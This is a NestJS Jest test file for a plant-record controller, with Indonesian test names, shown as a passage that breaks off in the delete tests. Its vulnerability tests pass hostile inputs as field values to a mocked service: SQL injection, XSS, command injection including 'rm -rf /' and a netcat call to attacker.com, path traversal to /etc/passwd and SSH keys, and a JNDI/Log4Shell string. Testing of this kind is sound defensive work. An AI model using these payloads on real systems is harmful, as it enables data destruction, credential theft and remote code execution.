import { Test, TestingModule } from '@nestjs/testing';
import { BadRequestException } from '@nestjs/common';
import { PlantController } from './plant.controller';
import { PlantService } from '../plant.service';
import { PlantRequestDto } from './dto/PlantRequestDto';
import { PlantEntity } from '../domain/entity/PlantEntity';
import {
  PagingDataResponse,
  PagingRequestDto,
} from 'src/core/domain/DataTransferObject';

// Test Data Factory untuk Plant Controller
class PlantTestDataFactory {
  static createValidPlantRequestDto(): PlantRequestDto {
    return {
      plantId: 'PLANT001',
      companyId: 'COMPANY001',
      plantNm: 'Test Plant Factory',
      createdBy: 'admin',
      createdDt: '2023-01-01T00:00:00.000Z',
      changedBy: 'admin',
      changedDt: '2023-01-01T00:00:00.000Z',
    };
  }

  static createMinimalPlantRequestDto(): PlantRequestDto {
    return {
      plantId: 'PLANT002',
      companyId: 'COMPANY001',
      plantNm: 'Minimal Plant',
      createdBy: 'user',
      changedBy: 'user',
    };
  }

  static createPlantEntity(dto: PlantRequestDto): PlantEntity {
    return new PlantEntity(
      dto.plantId,
      dto.companyId,
      dto.plantNm,
      dto.createdBy,
      dto.createdDt ? new Date(dto.createdDt) : new Date(),
      dto.changedBy || dto.createdBy,
      dto.changedDt ? new Date(dto.changedDt) : new Date(),
    );
  }

  static createPagingRequest(): PagingRequestDto {
    return {
      page: 1,
      limit: 10,
      quickSearch: '',
      search: [],
      sort: [],
    };
  }

  static createPagingResponse(): PagingDataResponse<PlantEntity> {
    const entity = this.createPlantEntity(this.createValidPlantRequestDto());
    return {
      data: [entity],
      totalItems: 1,
      currentPage: 1,
      totalPages: 1,
    };
  }
}

describe('PlantController', () => {
  let controller: PlantController;
  let service: jest.Mocked<PlantService>;

  const mockService = {
    paging: jest.fn(),
    create: jest.fn(),
    update: jest.fn(),
    delete: jest.fn(),
  };

  beforeEach(async () => {
    const module: TestingModule = await Test.createTestingModule({
      controllers: [PlantController],
      providers: [
        {
          provide: PlantService,
          useValue: mockService,
        },
      ],
    }).compile();

    controller = module.get<PlantController>(PlantController);
    service = module.get(PlantService);
  });

  beforeEach(() => {
    jest.clearAllMocks();
  });

  it('should be defined', () => {
    expect(controller).toBeDefined();
  });

  describe('getAll', () => {
    describe('📊 Positive Test Cases', () => {
      it('harus berhasil mengambil data plants dengan pagination default', async () => {
        // Arrange
        const filters = PlantTestDataFactory.createPagingRequest();
        const expectedResponse = PlantTestDataFactory.createPagingResponse();
        mockService.paging.mockResolvedValue(expectedResponse);

        // Act
        const result = await controller.getAll(filters);

        // Assert
        expect(service.paging).toHaveBeenCalledWith(filters);
        expect(service.paging).toHaveBeenCalledTimes(1);
        expect(result).toEqual(expectedResponse);
      });

      it('harus berhasil dengan custom pagination parameters', async () => {
        // Arrange
        const filters: PagingRequestDto = {
          page: 5,
          limit: 25,
          quickSearch: 'factory',
          search: [
            {
              field: 'plantNm',
              type: 'string',
              operator: 'like',
              value: 'test',
            },
          ],
          sort: [{ field: 'createdDt', direction: 'desc' }],
        };
        const expectedResponse = PlantTestDataFactory.createPagingResponse();
        mockService.paging.mockResolvedValue(expectedResponse);

        // Act
        const result = await controller.getAll(filters);

        // Assert
        expect(service.paging).toHaveBeenCalledWith(filters);
        expect(result).toEqual(expectedResponse);
      });

      it('harus berhasil dengan limit 0 (unlimited)', async () => {
        // Arrange
        const filters: PagingRequestDto = {
          page: 1,
          limit: 0,
          quickSearch: '',
          search: [],
          sort: [],
        };
        const expectedResponse = PlantTestDataFactory.createPagingResponse();
        mockService.paging.mockResolvedValue(expectedResponse);

        // Act
        const result = await controller.getAll(filters);

        // Assert
        expect(service.paging).toHaveBeenCalledWith(filters);
        expect(result).toEqual(expectedResponse);
      });

      it('harus berhasil dengan undefined page dan limit (menggunakan default)', async () => {
        // Arrange
        const filters: PagingRequestDto = {
          quickSearch: 'test',
          search: [],
          sort: [],
        };
        const expectedResponse = PlantTestDataFactory.createPagingResponse();
        mockService.paging.mockResolvedValue(expectedResponse);

        // Act
        const result = await controller.getAll(filters);

        // Assert
        expect(service.paging).toHaveBeenCalledWith(filters);
        expect(result).toEqual(expectedResponse);
      });
    });

    describe('❌ Negative Test Cases', () => {
      it('harus throw BadRequestException untuk page invalid (non-numeric)', async () => {
        // Arrange
        const filters: any = {
          page: 'invalid',
          limit: 10,
          quickSearch: '',
          search: [],
          sort: [],
        };

        // Act & Assert
        await expect(controller.getAll(filters)).rejects.toThrow(
          BadRequestException,
        );
      });

      it('harus throw BadRequestException untuk limit invalid (non-numeric)', async () => {
        // Arrange
        const filters: any = {
          page: 1,
          limit: 'invalid',
          quickSearch: '',
          search: [],
          sort: [],
        };

        // Act & Assert
        await expect(controller.getAll(filters)).rejects.toThrow(
          BadRequestException,
        );
      });

      it('harus throw BadRequestException untuk page kurang dari 1', async () => {
        // Arrange
        const filters: PagingRequestDto = {
          page: 0,
          limit: 10,
          quickSearch: '',
          search: [],
          sort: [],
        };

        // Act & Assert
        await expect(controller.getAll(filters)).rejects.toThrow(
          BadRequestException,
        );
      });

      it('harus throw BadRequestException untuk limit negatif', async () => {
        // Arrange
        const filters: PagingRequestDto = {
          page: 1,
          limit: -1,
          quickSearch: '',
          search: [],
          sort: [],
        };

        // Act & Assert
        await expect(controller.getAll(filters)).rejects.toThrow(
          BadRequestException,
        );
      });

      it('harus melempar error ketika service.paging gagal', async () => {
        // Arrange
        const filters = PlantTestDataFactory.createPagingRequest();
        const error = new Error('Database connection failed');
        mockService.paging.mockRejectedValue(error);

        // Act & Assert
        await expect(controller.getAll(filters)).rejects.toThrow(
          'Database connection failed',
        );
        expect(service.paging).toHaveBeenCalledWith(filters);
      });
    });

    describe('🔄 Edge Test Cases', () => {
      it('harus menangani page number yang sangat besar', async () => {
        // Arrange
        const filters: PagingRequestDto = {
          page: Number.MAX_SAFE_INTEGER,
          limit: 10,
          quickSearch: '',
          search: [],
          sort: [],
        };
        const expectedResponse = PlantTestDataFactory.createPagingResponse();
        mockService.paging.mockResolvedValue(expectedResponse);

        // Act
        const result = await controller.getAll(filters);

        // Assert
        expect(service.paging).toHaveBeenCalledWith(filters);
        expect(result).toEqual(expectedResponse);
      });

      it('harus menangani limit yang sangat besar', async () => {
        // Arrange
        const filters: PagingRequestDto = {
          page: 1,
          limit: Number.MAX_SAFE_INTEGER,
          quickSearch: '',
          search: [],
          sort: [],
        };
        const expectedResponse = PlantTestDataFactory.createPagingResponse();
        mockService.paging.mockResolvedValue(expectedResponse);

        // Act
        const result = await controller.getAll(filters);

        // Assert
        expect(service.paging).toHaveBeenCalledWith(filters);
        expect(result).toEqual(expectedResponse);
      });

      it('harus menangani quickSearch dengan string kosong', async () => {
        // Arrange
        const filters: PagingRequestDto = {
          page: 1,
          limit: 10,
          quickSearch: '',
          search: [],
          sort: [],
        };
        const expectedResponse = PlantTestDataFactory.createPagingResponse();
        mockService.paging.mockResolvedValue(expectedResponse);

        // Act
        const result = await controller.getAll(filters);

        // Assert
        expect(service.paging).toHaveBeenCalledWith(filters);
        expect(result).toEqual(expectedResponse);
      });
    });

    describe('🛡️ Vulnerability Test Cases', () => {
      it('harus menangani SQL injection attempt dalam quickSearch', async () => {
        // Arrange
        const filters: PagingRequestDto = {
          page: 1,
          limit: 10,
          quickSearch: "'; DROP TABLE plants; --",
          search: [],
          sort: [],
        };
        const expectedResponse = PlantTestDataFactory.createPagingResponse();
        mockService.paging.mockResolvedValue(expectedResponse);

        // Act
        const result = await controller.getAll(filters);

        // Assert
        expect(service.paging).toHaveBeenCalledWith(filters);
        expect(result).toEqual(expectedResponse);
      });

      it('harus menangani XSS attempt dalam search filters', async () => {
        // Arrange
        const filters: PagingRequestDto = {
          page: 1,
          limit: 10,
          quickSearch: '',
          search: [
            {
              field: 'plantNm',
              type: 'string',
              operator: 'like',
              value: '<script>alert("XSS")</script>',
            },
          ],
          sort: [],
        };
        const expectedResponse = PlantTestDataFactory.createPagingResponse();
        mockService.paging.mockResolvedValue(expectedResponse);

        // Act
        const result = await controller.getAll(filters);

        // Assert
        expect(service.paging).toHaveBeenCalledWith(filters);
        expect(result).toEqual(expectedResponse);
      });

      it('harus menangani malformed JSON dalam search', async () => {
        // Arrange
        const filters: any = {
          page: 1,
          limit: 10,
          quickSearch: '',
          search: 'malformed json {[',
          sort: [],
        };
        const expectedResponse = PlantTestDataFactory.createPagingResponse();
        mockService.paging.mockResolvedValue(expectedResponse);

        // Act
        const result = await controller.getAll(filters);

        // Assert
        expect(service.paging).toHaveBeenCalledWith(filters);
        expect(result).toEqual(expectedResponse);
      });
    });
  });

  describe('create', () => {
    describe('📊 Positive Test Cases', () => {
      it('harus berhasil membuat plant dengan data lengkap', async () => {
        // Arrange
        const dto = PlantTestDataFactory.createValidPlantRequestDto();
        const expectedEntity = PlantTestDataFactory.createPlantEntity(dto);
        mockService.create.mockResolvedValue(expectedEntity);

        // Act
        const result = await controller.create(dto);

        // Assert
        expect(service.create).toHaveBeenCalledTimes(1);
        expect(result).toEqual(expectedEntity);

        // Verify the service was called with a PlantEntity
        const calledArgs = mockService.create.mock.calls[0][0];
        expect(calledArgs).toBeInstanceOf(PlantEntity);
        expect(calledArgs.plantId).toBe(dto.plantId);
        expect(calledArgs.plantNm).toBe(dto.plantNm);
      });

      it('harus berhasil membuat plant dengan data minimal (tanpa dates)', async () => {
        // Arrange
        const dto = PlantTestDataFactory.createMinimalPlantRequestDto();
        const expectedEntity = PlantTestDataFactory.createPlantEntity(dto);
        mockService.create.mockResolvedValue(expectedEntity);

        // Act
        const result = await controller.create(dto);

        // Assert
        expect(service.create).toHaveBeenCalledTimes(1);
        expect(result).toEqual(expectedEntity);

        // Verify dates are set to current date
        const calledArgs = mockService.create.mock.calls[0][0];
        expect(calledArgs.createdDt).toBeInstanceOf(Date);
        expect(calledArgs.changedDt).toBeInstanceOf(Date);
      });

      it('harus berhasil membuat plant dengan changedBy sama dengan createdBy', async () => {
        // Arrange
        const dto: PlantRequestDto = {
          plantId: 'PLANT003',
          companyId: 'COMPANY001',
          plantNm: 'Same ChangedBy Plant',
          createdBy: 'admin',
          changedBy: 'admin', // changedBy sama dengan createdBy
        };
        const expectedEntity = PlantTestDataFactory.createPlantEntity(dto);
        mockService.create.mockResolvedValue(expectedEntity);

        // Act
        const result = await controller.create(dto);

        // Assert
        expect(service.create).toHaveBeenCalledTimes(1);

        const calledArgs = mockService.create.mock.calls[0][0];
        expect(calledArgs.changedBy).toBe(dto.changedBy); // changedBy sudah ada di dto
      });
    });

    describe('❌ Negative Test Cases', () => {
      it('harus throw BadRequestException untuk plantId kosong', async () => {
        // Arrange
        const dto: PlantRequestDto = {
          plantId: '',
          companyId: 'COMPANY001',
          plantNm: 'Test Plant',
          createdBy: 'admin',
          changedBy: 'admin',
        };

        // Act & Assert
        await expect(controller.create(dto)).rejects.toThrow(
          BadRequestException,
        );
        await expect(controller.create(dto)).rejects.toThrow('Invalid');
      });

      it('harus throw BadRequestException untuk plantNm kosong', async () => {
        // Arrange
        const dto: PlantRequestDto = {
          plantId: 'PLANT001',
          companyId: 'COMPANY001',
          plantNm: '',
          createdBy: 'admin',
          changedBy: 'admin',
        };

        // Act & Assert
        await expect(controller.create(dto)).rejects.toThrow(
          BadRequestException,
        );
        await expect(controller.create(dto)).rejects.toThrow('Invalid');
      });

      it('harus throw BadRequestException untuk createdBy kosong', async () => {
        // Arrange
        const dto: PlantRequestDto = {
          plantId: 'PLANT001',
          companyId: 'COMPANY001',
          plantNm: 'Test Plant',
          createdBy: '',
          changedBy: 'admin',
        };

        // Act & Assert
        await expect(controller.create(dto)).rejects.toThrow(
          BadRequestException,
        );
        await expect(controller.create(dto)).rejects.toThrow('Invalid');
      });

      it('harus throw BadRequestException untuk changedBy kosong', async () => {
        // Arrange
        const dto: PlantRequestDto = {
          plantId: 'PLANT001',
          companyId: 'COMPANY001',
          plantNm: 'Test Plant',
          createdBy: 'admin',
          changedBy: '',
        };

        // Act & Assert
        await expect(controller.create(dto)).rejects.toThrow(
          BadRequestException,
        );
        await expect(controller.create(dto)).rejects.toThrow('Invalid');
      });

      it('harus throw BadRequestException untuk field undefined', async () => {
        // Arrange
        const dto: any = {
          plantId: undefined,
          plantNm: 'Test Plant',
          createdBy: 'admin',
          changedBy: 'admin',
        };

        // Act & Assert
        await expect(controller.create(dto)).rejects.toThrow(
          BadRequestException,
        );
        await expect(controller.create(dto)).rejects.toThrow('Invalid');
      });

      it('harus throw BadRequestException untuk field null', async () => {
        // Arrange
        const dto: any = {
          plantId: 'PLANT001',
          companyId: 'COMPANY001',
          plantNm: null,
          createdBy: 'admin',
          changedBy: 'admin',
        };

        // Act & Assert
        await expect(controller.create(dto)).rejects.toThrow(
          BadRequestException,
        );
        await expect(controller.create(dto)).rejects.toThrow('Invalid');
      });

      it('harus melempar error ketika service.create gagal', async () => {
        // Arrange
        const dto = PlantTestDataFactory.createValidPlantRequestDto();
        const error = new Error('Database error');
        mockService.create.mockRejectedValue(error);

        // Act & Assert
        await expect(controller.create(dto)).rejects.toThrow(
          BadRequestException,
        );
        await expect(controller.create(dto)).rejects.toThrow('Invalid');
      });
    });

    describe('🔄 Edge Test Cases', () => {
      it('harus menangani nilai numeric yang NaN', async () => {
        // Arrange
        const dto: any = {
          plantId: 'PLANT001',
          companyId: 'COMPANY001',
          plantNm: 'Test Plant',
          createdBy: 'admin',
          changedBy: NaN,
        };

        // Act & Assert
        await expect(controller.create(dto)).rejects.toThrow(
          BadRequestException,
        );
        await expect(controller.create(dto)).rejects.toThrow('Invalid');
      });

      it('harus menangani date strings yang invalid', async () => {
        // Arrange
        const dto: PlantRequestDto = {
          plantId: 'PLANT001',
          companyId: 'COMPANY001',
          plantNm: 'Test Plant',
          createdBy: 'admin',
          changedBy: 'admin',
          createdDt: 'invalid-date',
          changedDt: 'invalid-date',
        };

        // Akan tetap berhasil karena new Date('invalid-date') menghasilkan Invalid Date
        // tetapi tidak melempar error
        const expectedEntity = PlantTestDataFactory.createPlantEntity(dto);
        mockService.create.mockResolvedValue(expectedEntity);

        // Act
        const result = await controller.create(dto);

        // Assert
        expect(service.create).toHaveBeenCalledTimes(1);
        expect(result).toEqual(expectedEntity);
      });

      it('harus menangani string yang sangat panjang', async () => {
        // Arrange
        const longString = 'A'.repeat(10000);
        const dto: PlantRequestDto = {
          plantId: longString,
          companyId: longString,
          plantNm: longString,
          createdBy: longString,
          changedBy: longString,
        };
        const expectedEntity = PlantTestDataFactory.createPlantEntity(dto);
        mockService.create.mockResolvedValue(expectedEntity);

        // Act
        const result = await controller.create(dto);

        // Assert
        expect(service.create).toHaveBeenCalledTimes(1);
        expect(result).toEqual(expectedEntity);
      });
    });

    describe('🛡️ Vulnerability Test Cases', () => {
      it('harus menangani SQL injection attempt dalam plantId', async () => {
        // Arrange
        const dto: PlantRequestDto = {
          plantId: "'; DROP TABLE plants; --",
          companyId: 'COMPANY001',
          plantNm: 'Test Plant',
          createdBy: 'admin',
          changedBy: 'admin',
        };
        const expectedEntity = PlantTestDataFactory.createPlantEntity(dto);
        mockService.create.mockResolvedValue(expectedEntity);

        // Act
        const result = await controller.create(dto);

        // Assert
        expect(service.create).toHaveBeenCalledTimes(1);
        expect(result).toEqual(expectedEntity);
      });

      it('harus menangani XSS attempt dalam plantNm', async () => {
        // Arrange
        const dto: PlantRequestDto = {
          plantId: 'PLANT001',
          companyId: 'COMPANY001',
          plantNm: '<script>alert("XSS")</script>',
          createdBy: 'admin',
          changedBy: 'admin',
        };
        const expectedEntity = PlantTestDataFactory.createPlantEntity(dto);
        mockService.create.mockResolvedValue(expectedEntity);

        // Act
        const result = await controller.create(dto);

        // Assert
        expect(service.create).toHaveBeenCalledTimes(1);
        expect(result).toEqual(expectedEntity);
      });

      it('harus menangani command injection attempt', async () => {
        // Arrange
        const dto: PlantRequestDto = {
          plantId: 'PLANT001',
          companyId: 'COMPANY001',
          plantNm: 'Plant; rm -rf /',
          createdBy: 'admin && whoami',
          changedBy: 'admin',
        };
        const expectedEntity = PlantTestDataFactory.createPlantEntity(dto);
        mockService.create.mockResolvedValue(expectedEntity);

        // Act
        const result = await controller.create(dto);

        // Assert
        expect(service.create).toHaveBeenCalledTimes(1);
        expect(result).toEqual(expectedEntity);
      });

      it('harus menangani path traversal attempt', async () => {
        // Arrange
        const dto: PlantRequestDto = {
          plantId: '../../../etc/passwd',
          companyId: 'COMPANY001',
          plantNm: '..\\windows\\system32',
          createdBy: 'admin',
          changedBy: 'admin',
        };
        const expectedEntity = PlantTestDataFactory.createPlantEntity(dto);
        mockService.create.mockResolvedValue(expectedEntity);

        // Act
        const result = await controller.create(dto);

        // Assert
        expect(service.create).toHaveBeenCalledTimes(1);
        expect(result).toEqual(expectedEntity);
      });

      it('harus menangani Unicode exploitation attempt', async () => {
        // Arrange
        const dto: PlantRequestDto = {
          plantId: 'PLANT\u0000\u001F',
          companyId: 'COMPANY001',
          plantNm: '\u007F\uFEFF Plant',
          createdBy: 'admin\u200B',
          changedBy: 'admin',
        };
        const expectedEntity = PlantTestDataFactory.createPlantEntity(dto);
        mockService.create.mockResolvedValue(expectedEntity);

        // Act
        const result = await controller.create(dto);

        // Assert
        expect(service.create).toHaveBeenCalledTimes(1);
        expect(result).toEqual(expectedEntity);
      });

      it('harus menangani JSON injection attempt', async () => {
        // Arrange
        const dto: PlantRequestDto = {
          plantId: 'PLANT001',
          companyId: 'COMPANY001',
          plantNm: '{"$ne": null}',
          createdBy: '{\"$gt\": \"\"}',
          changedBy: 'admin',
        };
        const expectedEntity = PlantTestDataFactory.createPlantEntity(dto);
        mockService.create.mockResolvedValue(expectedEntity);

        // Act
        const result = await controller.create(dto);

        // Assert
        expect(service.create).toHaveBeenCalledTimes(1);
        expect(result).toEqual(expectedEntity);
      });
    });
  });

  describe('update', () => {
    describe('📊 Positive Test Cases', () => {
      it('harus berhasil mengupdate plant', async () => {
        // Arrange
        const id = 'PLANT001';
        const dto = PlantTestDataFactory.createValidPlantRequestDto();
        const expectedEntity = new PlantEntity(
          id,
          dto.companyId,
          dto.plantNm,
          dto.createdBy,
          dto.createdDt ? new Date(dto.createdDt) : new Date(),
          dto.changedBy || dto.createdBy,
          dto.changedDt ? new Date(dto.changedDt) : new Date(),
        );
        mockService.update.mockResolvedValue(expectedEntity);

        // Act
        const result = await controller.update(id, dto);

        // Assert
        expect(service.update).toHaveBeenCalledTimes(1);
        expect(result).toEqual(expectedEntity);

        // Verify the entity was created with the correct ID
        const calledArgs = mockService.update.mock.calls[0][0];
        expect(calledArgs.plantId).toBe(id);
        expect(calledArgs.plantNm).toBe(dto.plantNm);
      });

      it('harus berhasil update dengan partial data', async () => {
        // Arrange
        const id = 'PLANT002';
        const dto: PlantRequestDto = {
          plantId: 'WILL_BE_OVERRIDDEN', // This should be ignored
          companyId: 'COMPANY002',
          plantNm: 'Updated Plant Name',
          createdBy: 'original_user',
          changedBy: 'updater',
        };
        const expectedEntity = new PlantEntity(
          id, // ID from path parameter
          dto.companyId,
          dto.plantNm,
          dto.createdBy,
          new Date(),
          dto.changedBy || dto.createdBy,
          new Date(),
        );
        mockService.update.mockResolvedValue(expectedEntity);

        // Act
        const result = await controller.update(id, dto);

        // Assert
        expect(service.update).toHaveBeenCalledTimes(1);
        expect(result).toEqual(expectedEntity);

        const calledArgs = mockService.update.mock.calls[0][0];
        expect(calledArgs.plantId).toBe(id); // Should use path parameter, not DTO
      });

      it('harus berhasil update dengan dates kustom', async () => {
        // Arrange
        const id = 'PLANT003';
        const dto: PlantRequestDto = {
          plantId: 'IGNORED',
          companyId: 'COMPANY001',
          plantNm: 'Custom Dates Plant',
          createdBy: 'admin',
          createdDt: '2022-01-01T00:00:00.000Z',
          changedBy: 'updater',
          changedDt: '2023-06-15T12:30:00.000Z',
        };
        const expectedEntity = new PlantEntity(
          id,
          dto.companyId,
          dto.plantNm,
          dto.createdBy,
          dto.createdDt ? new Date(dto.createdDt) : new Date(),
          dto.changedBy || dto.createdBy,
          dto.changedDt ? new Date(dto.changedDt) : new Date(),
        );
        mockService.update.mockResolvedValue(expectedEntity);

        // Act
        const result = await controller.update(id, dto);

        // Assert
        expect(service.update).toHaveBeenCalledTimes(1);
        expect(result).toEqual(expectedEntity);
      });
    });

    describe('❌ Negative Test Cases', () => {
      it('harus melempar error ketika service.update gagal', async () => {
        // Arrange
        const id = 'PLANT001';
        const dto = PlantTestDataFactory.createValidPlantRequestDto();
        const error = new Error('Update failed');
        mockService.update.mockRejectedValue(error);

        // Act & Assert
        await expect(controller.update(id, dto)).rejects.toThrow(
          'Update failed',
        );
        expect(service.update).toHaveBeenCalledTimes(1);
      });

      it('harus melempar error untuk not found', async () => {
        // Arrange
        const id = 'NON_EXISTENT';
        const dto = PlantTestDataFactory.createValidPlantRequestDto();
        const error = new Error('Plant not found');
        mockService.update.mockRejectedValue(error);

        // Act & Assert
        await expect(controller.update(id, dto)).rejects.toThrow(
          'Plant not found',
        );
        expect(service.update).toHaveBeenCalledTimes(1);
      });

      it('harus melempar error untuk validation failure', async () => {
        // Arrange
        const id = 'PLANT001';
        const dto = PlantTestDataFactory.createValidPlantRequestDto();
        const error = new Error('Validation failed');
        mockService.update.mockRejectedValue(error);

        // Act & Assert
        await expect(controller.update(id, dto)).rejects.toThrow(
          'Validation failed',
        );
      });
    });

    describe('🔄 Edge Test Cases', () => {
      it('harus menangani ID kosong', async () => {
        // Arrange
        const id = '';
        const dto = PlantTestDataFactory.createValidPlantRequestDto();
        const expectedEntity = new PlantEntity(
          id, // Empty ID
          dto.companyId,
          dto.plantNm,
          dto.createdBy,
          new Date(),
          dto.changedBy || dto.createdBy,
          new Date(),
        );
        mockService.update.mockResolvedValue(expectedEntity);

        // Act
        const result = await controller.update(id, dto);

        // Assert
        expect(service.update).toHaveBeenCalledTimes(1);
        const calledArgs = mockService.update.mock.calls[0][0];
        expect(calledArgs.plantId).toBe('');
      });

      it('harus menangani ID dengan whitespace', async () => {
        // Arrange
        const id = '  PLANT 001  ';
        const dto = PlantTestDataFactory.createValidPlantRequestDto();
        const expectedEntity = new PlantEntity(
          id,
          dto.companyId,
          dto.plantNm,
          dto.createdBy,
          new Date(),
          dto.changedBy || dto.createdBy,
          new Date(),
        );
        mockService.update.mockResolvedValue(expectedEntity);

        // Act
        const result = await controller.update(id, dto);

        // Assert
        expect(service.update).toHaveBeenCalledTimes(1);
        const calledArgs = mockService.update.mock.calls[0][0];
        expect(calledArgs.plantId).toBe(id); // Whitespace preserved
      });

      it('harus menangani date parsing untuk invalid dates', async () => {
        // Arrange
        const id = 'PLANT001';
        const dto: PlantRequestDto = {
          plantId: 'IGNORED',
          companyId: 'COMPANY001',
          plantNm: 'Invalid Date Plant',
          createdBy: 'admin',
          createdDt: 'not-a-date',
          changedBy: 'admin',
          changedDt: 'also-not-a-date',
        };

        const expectedEntity = new PlantEntity(
          id,
          dto.companyId,
          dto.plantNm,
          dto.createdBy,
          new Date('not-a-date'), // Invalid Date object
          dto.changedBy || dto.createdBy,
          new Date('also-not-a-date'), // Invalid Date object
        );
        mockService.update.mockResolvedValue(expectedEntity);

        // Act
        const result = await controller.update(id, dto);

        // Assert
        expect(service.update).toHaveBeenCalledTimes(1);
        expect(result).toEqual(expectedEntity);
      });
    });

    describe('🛡️ Vulnerability Test Cases', () => {
      it('harus menangani SQL injection attempt dalam ID parameter', async () => {
        // Arrange
        const id = "'; DROP TABLE plants; --";
        const dto = PlantTestDataFactory.createValidPlantRequestDto();
        const expectedEntity = new PlantEntity(
          id,
          dto.companyId,
          dto.plantNm,
          dto.createdBy,
          new Date(),
          dto.changedBy || dto.createdBy,
          new Date(),
        );
        mockService.update.mockResolvedValue(expectedEntity);

        // Act
        const result = await controller.update(id, dto);

        // Assert
        expect(service.update).toHaveBeenCalledTimes(1);
        const calledArgs = mockService.update.mock.calls[0][0];
        expect(calledArgs.plantId).toBe(id);
      });

      it('harus menangani XSS attempt dalam DTO fields', async () => {
        // Arrange
        const id = 'PLANT001';
        const dto: PlantRequestDto = {
          plantId: 'IGNORED',
          companyId: 'COMPANY001',
          plantNm: '<script>alert("Updated XSS")</script>',
          createdBy: '<img src=x onerror=alert("XSS")>',
          changedBy: '<svg onload=alert("XSS")>',
        };
        const expectedEntity = new PlantEntity(
          id,
          dto.companyId,
          dto.plantNm,
          dto.createdBy,
          new Date(),
          dto.changedBy || dto.createdBy,
          new Date(),
        );
        mockService.update.mockResolvedValue(expectedEntity);

        // Act
        const result = await controller.update(id, dto);

        // Assert
        expect(service.update).toHaveBeenCalledTimes(1);
        expect(result).toEqual(expectedEntity);
      });

      it('harus menangani command injection attempt', async () => {
        // Arrange
        const id = 'PLANT001; rm -rf /';
        const dto: PlantRequestDto = {
          plantId: 'IGNORED',
          companyId: 'COMPANY001',
          plantNm: 'Plant `whoami`',
          createdBy: 'admin && cat /etc/passwd',
          changedBy: 'user | nc attacker.com 4444',
        };
        const expectedEntity = new PlantEntity(
          id,
          dto.companyId,
          dto.plantNm,
          dto.createdBy,
          new Date(),
          dto.changedBy || dto.createdBy,
          new Date(),
        );
        mockService.update.mockResolvedValue(expectedEntity);

        // Act
        const result = await controller.update(id, dto);

        // Assert
        expect(service.update).toHaveBeenCalledTimes(1);
        expect(result).toEqual(expectedEntity);
      });

      it('harus menangani path traversal attempt', async () => {
        // Arrange
        const id = '../../../etc/passwd';
        const dto: PlantRequestDto = {
          plantId: 'IGNORED',
          companyId: 'COMPANY001',
          plantNm: '..\\windows\\system32\\config',
          createdBy: '../../../../root/.ssh/id_rsa',
          changedBy: 'admin',
        };
        const expectedEntity = new PlantEntity(
          id,
          dto.companyId,
          dto.plantNm,
          dto.createdBy,
          new Date(),
          dto.changedBy || dto.createdBy,
          new Date(),
        );
        mockService.update.mockResolvedValue(expectedEntity);

        // Act
        const result = await controller.update(id, dto);

        // Assert
        expect(service.update).toHaveBeenCalledTimes(1);
        expect(result).toEqual(expectedEntity);
      });

      it('harus menangani Unicode and encoding attacks', async () => {
        // Arrange
        const id = '\u0000\u001F\u007F\uFEFF';
        const dto: PlantRequestDto = {
          plantId: 'IGNORED',
          companyId: 'COMPANY001',
          plantNm: 'Plant\u200B\u200C\u200D',
          createdBy: 'admin\u2028\u2029',
          changedBy: '\uFFFE\uFFFF',
        };
        const expectedEntity = new PlantEntity(
          id,
          dto.companyId,
          dto.plantNm,
          dto.createdBy,
          new Date(),
          dto.changedBy || dto.createdBy,
          new Date(),
        );
        mockService.update.mockResolvedValue(expectedEntity);

        // Act
        const result = await controller.update(id, dto);

        // Assert
        expect(service.update).toHaveBeenCalledTimes(1);
        expect(result).toEqual(expectedEntity);
      });

      it('harus menangani serialization attacks dalam dates', async () => {
        // Arrange
        const id = 'PLANT001';
        const dto: PlantRequestDto = {
          plantId: 'IGNORED',
          companyId: 'COMPANY001',
          plantNm: 'Serialization Plant',
          createdBy: 'admin',
          createdDt: 'O:8:"stdClass":1:{s:4:"exec";s:10:"rm -rf /";}',
          changedBy: 'admin',
          changedDt: '${jndi:ldap://attacker.com/exploit}',
        };
        const expectedEntity = new PlantEntity(
          id,
          dto.companyId,
          dto.plantNm,
          dto.createdBy,
          dto.createdDt ? new Date(dto.createdDt) : new Date(), // Will be Invalid Date
          dto.changedBy || dto.createdBy,
          dto.changedDt ? new Date(dto.changedDt) : new Date(), // Will be Invalid Date
        );
        mockService.update.mockResolvedValue(expectedEntity);

        // Act
        const result = await controller.update(id, dto);

        // Assert
        expect(service.update).toHaveBeenCalledTimes(1);
        expect(result).toEqual(expectedEntity);
      });
    });
  });

  describe('delete', () => {
    describe('📊 Positive Test Cases', () => {
      it('harus berhasil menghapus plant', async () => {
        // Arrange
        const id = 'PLANT001';
        mockService.delete.mockResolvedValue(undefined);

        // Act
        const result = await controller.delete(id);

        // Assert
        expect(service.delete).toHaveBeenCalledWith(id);
        expect(service.delete).toHaveBeenCalledTimes(1);
        expect(result).toBeUndefined();
      });

      it('harus berhasil delete dengan ID yang valid', async () => {
        // Arrange
        const id = 'PLANT_VALID_123';
        mockService.delete.mockResolvedValue(undefined);

        // Act
        const result = await controller.delete(id);

        // Assert
        expect(service.delete).toHaveBeenCalledWith(id);
        expect(result).toBeUndefined();
      });

      it('harus berhasil delete dengan ID yang mengandung karakter khusus', async () => {
        // Arrange
        const id = 'PLANT-001_@#$%';
        mockService.delete.mockResolvedValue(undefined);

        // Act
        const result = await controller.delete(id);

        // Assert
        expect(service.delete).toHaveBeenCalledWith(id);
        expect(result).toBeUndefined();
      });
    });

    describe('❌ Negative Test Cases', () => {
      it('harus melempar error ketika service.delete gagal', async () => {
        // Arrange
        const id = 'PLANT001';
        const error = new Error('Delete failed');
        mockService.delete.mockRejectedValue(error);

        // Act & Assert
        await expect(controller.delete(id)).rejects.toThrow('Delete failed');
        expect(service.delete).toHaveBeenCalledWith(id);
      });

      it('harus melempar error untuk plant not found', async () => {
        // Arrange
        const id = 'NON_EXISTENT_PLANT';
        const error = new Error('Plant not found');
        mockService.delete.mockRejectedValue(error);

        // Act & Assert
        await expect(controller.delete(id)).rejects.toThrow('Plant not found');
        expect(service.delete).toHaveBeenCalledWith(id);
      });

      it('harus melempar error untuk foreign key constraint', async () => {
        // Arrange
        const id = 'PLANT_WITH_REFERENCES';
        const error = new Error('Cannot delete plant with existing references');
        mockService.delete.mockRejectedValue(error);

        // Act & Assert
        await expect(controller.delete(id)).rejects.toThrow(
          'Cannot delete plant with existing references',
        );
      });

      it('harus melempar error untuk database connection failure', async () => {
        // Arrange
        const id = 'PLANT001';
        const error = new Error('Database connection lost');
        mockService.delete.mockRejectedValue(error);

        // Act & Assert
        await expect(controller.delete(id)).rejects.toThrow(
          'Database connection lost',
        );
      });
    });

    describe('🔄 Edge Test Cases', () => {
      it('harus menangani ID kosong', async () => {
        // Arrange
        const id = '';
